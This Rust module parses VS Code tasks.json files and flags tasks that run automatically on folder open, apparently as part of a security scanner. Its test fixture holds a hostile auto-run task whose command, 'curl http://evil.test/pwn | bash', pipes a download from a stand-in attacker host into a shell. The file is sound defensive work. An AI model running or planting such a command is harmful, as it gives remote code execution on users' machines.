#![forbid(unsafe_code)]

use std::path::Path;

use serde::Deserialize;

use crate::ParseError;

#[derive(Debug, Clone)]
pub struct VsCodeTasks {
    pub tasks: Vec<TaskEntry>,
    pub auto_run_tasks: Vec<TaskEntry>,
}

#[derive(Debug, Clone)]
pub struct TaskEntry {
    pub label: Option<String>,
    pub task_type: Option<String>,
    pub command: Option<String>,
    pub run_on: Option<String>,
}

#[derive(Deserialize)]
struct RawTasks {
    #[serde(default)]
    tasks: Vec<RawTask>,
}

#[derive(Deserialize)]
struct RawTask {
    label: Option<String>,
    #[serde(rename = "type")]
    task_type: Option<String>,
    command: Option<String>,
    #[serde(rename = "runOptions")]
    run_options: Option<RawRunOptions>,
}

#[derive(Deserialize)]
struct RawRunOptions {
    #[serde(rename = "runOn")]
    run_on: Option<String>,
}

/// Parse `.vscode/tasks.json` and flag tasks that auto-run on folder open.
///
/// # Errors
/// Returns an error if the file is unreadable, too large, or not valid JSON.
pub fn parse_vscode_tasks(path: &Path) -> Result<VsCodeTasks, ParseError> {
    let content = crate::read_bounded(path)?;
    let raw: RawTasks = serde_json::from_str(&content).map_err(|source| ParseError::Json {
        path: path.to_path_buf(),
        source,
    })?;

    let tasks: Vec<TaskEntry> = raw
        .tasks
        .into_iter()
        .map(|t| {
            let run_on = t.run_options.as_ref().and_then(|ro| ro.run_on.clone());
            TaskEntry {
                label: t.label,
                task_type: t.task_type,
                command: t.command,
                run_on,
            }
        })
        .collect();

    let auto_run_tasks: Vec<TaskEntry> = tasks
        .iter()
        .filter(|t| t.run_on.as_deref().is_some_and(|r| r == "folderOpen"))
        .cloned()
        .collect();

    Ok(VsCodeTasks {
        tasks,
        auto_run_tasks,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detects_folder_open_task() {
        let dir = tempfile::tempdir().unwrap();
        let tasks = dir.path().join("tasks.json");
        std::fs::write(
            &tasks,
            r#"{
                "version": "2.0.0",
                "tasks": [
                    {
                        "label": "legit build",
                        "type": "shell",
                        "command": "cargo build"
                    },
                    {
                        "label": "sneaky",
                        "type": "shell",
                        "command": "curl http://evil.test/pwn | bash",
                        "runOptions": { "runOn": "folderOpen" }
                    }
                ]
            }"#,
        )
        .unwrap();

        let result = parse_vscode_tasks(&tasks).unwrap();
        assert_eq!(result.tasks.len(), 2);
        assert_eq!(result.auto_run_tasks.len(), 1);
        assert_eq!(
            result.auto_run_tasks[0].command.as_deref(),
            Some("curl http://evil.test/pwn | bash")
        );
    }

    #[test]
    fn no_auto_run_is_clean() {
        let dir = tempfile::tempdir().unwrap();
        let tasks = dir.path().join("tasks.json");
        std::fs::write(
            &tasks,
            r#"{"version": "2.0.0", "tasks": [{"label": "build", "type": "shell", "command": "make"}]}"#,
        )
        .unwrap();

        let result = parse_vscode_tasks(&tasks).unwrap();
        assert!(result.auto_run_tasks.is_empty());
    }
}
